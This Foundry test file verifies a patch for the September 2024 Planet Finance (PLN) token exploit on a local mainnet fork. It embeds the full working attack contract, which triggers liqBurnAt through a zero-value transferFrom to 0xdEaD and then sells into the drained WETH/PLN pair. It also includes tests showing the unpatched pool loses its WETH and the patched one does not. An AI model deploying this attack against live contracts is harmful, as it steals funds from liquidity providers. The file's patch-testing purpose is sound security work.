// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Planet Finance (PLN) exploit (Sep 2024).
//
// The fix (patch/fix.diff): in PLNTOKEN._transfer's fee-exempt branch, a transfer to
// 0xdEaD no longer calls liqBurnAt(), which moved almost all of the WETH/PLN pair's PLN
// to 0xdEaD and sync()ed the pair. The patched runtime in patch/runtime/<address>.hex is
// the patched source (patch/src/PLNTOKEN.sol) compiled with the on-chain contract's exact
// compiler settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-09-PLN_exp --match-path test/PLN_patch.sol -vv

interface IWETH {
    function balanceOf(address) external view returns (uint256);
    function withdraw(uint256) external;
    function approve(address, uint256) external returns (bool);
    function deposit() external payable;
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256,
        uint256,
        address[] calldata,
        address,
        uint256
    ) external;
}

interface IPLN {
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IPair {
    function getReserves() external view returns (uint112, uint112, uint32);
}

address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
address constant PLN = 0xe0c218e1633A5C76d57Ff4f11149F07BfFF16aeA;
address constant PAIR = 0x2b818DD5134CD1761dECdeaA157683a83D32C849;
address constant TEAM_WALLET = 0x3f5a63B89773986Fd436a65884fcD321DE77B832;
address constant DEAD = 0x000000000000000000000000000000000000dEaD;

/// The DeFiHackLabs attack from test/PLN_exp.sol (AttackerC), unchanged apart from the
/// contract name, so it can run against both versions.
contract PLNAttacker {
    receive() external payable {}

    function attack() public payable {
        IWETH(WETH).deposit{value: msg.value}();
        IWETH(WETH).approve(ROUTER, type(uint256).max);
        IPLN(PLN).approve(ROUTER, type(uint256).max);

        address[] memory path1 = new address[](2);
        path1[0] = WETH;
        path1[1] = PLN;
        IRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            msg.value, 0, path1, address(this), block.timestamp
        );

        IPLN(PLN).transferFrom(TEAM_WALLET, DEAD, 0);

        uint256 balPLN = IPLN(PLN).balanceOf(address(this));
        address[] memory path2 = new address[](2);
        path2[0] = PLN;
        path2[1] = WETH;
        IRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            balPLN, 0, path2, address(this), block.timestamp
        );

        uint256 balWETH = IWETH(WETH).balanceOf(address(this));
        IWETH(WETH).withdraw(balWETH);
        payable(tx.origin).call{value: address(this).balance}("");
    }
}

contract PLNPatchTest is Test {
    address constant ATTACKER = 0x67404bcd629E920100c594d62f3678340F40D95a;
    uint256 constant SEED = 0.9 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0xe0c218e1633a5c76d57ff4f11149f07bfff16aea.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 20681142);
        vm.deal(ATTACKER, SEED);
        vm.label(PLN, "PLNTOKEN");
        vm.label(PAIR, "WETH/PLN pair");
    }

    function _applyPatch() internal {
        vm.etch(PLN, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _attack() internal returns (uint256 pairWethBefore, uint256 pairWethAfter) {
        pairWethBefore = IWETH(WETH).balanceOf(PAIR);
        vm.startPrank(ATTACKER, ATTACKER);
        // CREATE2: the fork state already has code at the plain CREATE address (CreateCollision,
        // the same failure the original test/PLN_exp.sol hits).
        PLNAttacker attacker = new PLNAttacker{salt: bytes32(uint256(0x504c4e))}();
        attacker.attack{value: SEED}();
        vm.stopPrank();
        pairWethAfter = IWETH(WETH).balanceOf(PAIR);
        emit log_named_decimal_uint("attacker ETH after", ATTACKER.balance, 18);
        emit log_named_decimal_uint("pair WETH before", pairWethBefore, 18);
        emit log_named_decimal_uint("pair WETH after", pairWethAfter, 18);
        emit log_named_decimal_uint("pair PLN after", IPLN(PLN).balanceOf(PAIR), 9);
    }

    /// Control: the unpatched token lets the attack drain the pair's WETH.
    function test_vulnerable_exploitDrainsPool() public {
        (uint256 before_, uint256 after_) = _attack();
        assertGt(ATTACKER.balance, SEED + 160 ether, "vulnerable PLN should let the attacker drain the pool");
        assertLt(after_, before_ / 1000, "pool WETH drained");
    }

    /// Patched: the same attack burns nothing from the pair and makes no profit.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 deadBefore = IPLN(PLN).balanceOf(DEAD);
        (uint256 before_, uint256 after_) = _attack();
        assertLe(ATTACKER.balance, SEED, "attacker must not profit");
        assertGe(after_, before_, "pool keeps its WETH (plus the swap fees)");
        assertEq(IPLN(PLN).balanceOf(DEAD), deadBefore, "no PLN burned out of the pair");
        assertGt(IPLN(PLN).balanceOf(PAIR), 497_000_000e9, "pair keeps its PLN reserve");
    }

    /// Patched token still works: buys/sells, plain transfers, and a fee-exempt holder's
    /// transfer to 0xdEaD burns exactly its own tokens and leaves the pool untouched.
    function test_patched_transfersAndDeadBurnStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        vm.deal(alice, 1 ether);

        // Honest buy through the router.
        vm.startPrank(alice);
        IWETH(WETH).deposit{value: 1 ether}();
        IWETH(WETH).approve(ROUTER, type(uint256).max);
        IPLN(PLN).approve(ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = WETH;
        path[1] = PLN;
        IRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(1 ether, 0, path, alice, block.timestamp);
        uint256 bought = IPLN(PLN).balanceOf(alice);
        assertGt(bought, 0, "alice bought PLN");

        // Plain transfer.
        IPLN(PLN).transfer(bob, 1_000e9);
        assertEq(IPLN(PLN).balanceOf(bob), 1_000e9, "bob received");
        vm.stopPrank();

        // A fee-exempt holder sends tokens to 0xdEaD: only its own tokens move; the pair is untouched.
        deal(PLN, TEAM_WALLET, 5_000e9);
        (uint112 r0Before, uint112 r1Before,) = IPair(PAIR).getReserves();
        uint256 pairPlnBefore = IPLN(PLN).balanceOf(PAIR);
        uint256 deadBefore = IPLN(PLN).balanceOf(DEAD);
        vm.prank(TEAM_WALLET);
        IPLN(PLN).transfer(DEAD, 5_000e9);
        assertEq(IPLN(PLN).balanceOf(TEAM_WALLET), 0, "team wallet sent its tokens");
        assertEq(IPLN(PLN).balanceOf(DEAD), deadBefore + 5_000e9, "dead got exactly 5,000 PLN");
        assertEq(IPLN(PLN).balanceOf(PAIR), pairPlnBefore, "pair PLN unchanged");
        (uint112 r0After, uint112 r1After,) = IPair(PAIR).getReserves();
        assertEq(r0After, r0Before, "reserve0 unchanged");
        assertEq(r1After, r1Before, "reserve1 unchanged");

        // Honest sell back through the router.
        vm.startPrank(alice);
        uint256 sellAmount = IPLN(PLN).balanceOf(alice);
        path[0] = PLN;
        path[1] = WETH;
        IRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(sellAmount, 0, path, alice, block.timestamp);
        vm.stopPrank();
        uint256 wethBack = IWETH(WETH).balanceOf(alice);
        emit log_named_decimal_uint("alice WETH back after round trip", wethBack, 18);
        assertGt(wethBack, 0.99 ether, "round trip costs only the swap fees");
        assertLe(wethBack, 1 ether, "no free value");
    }
}
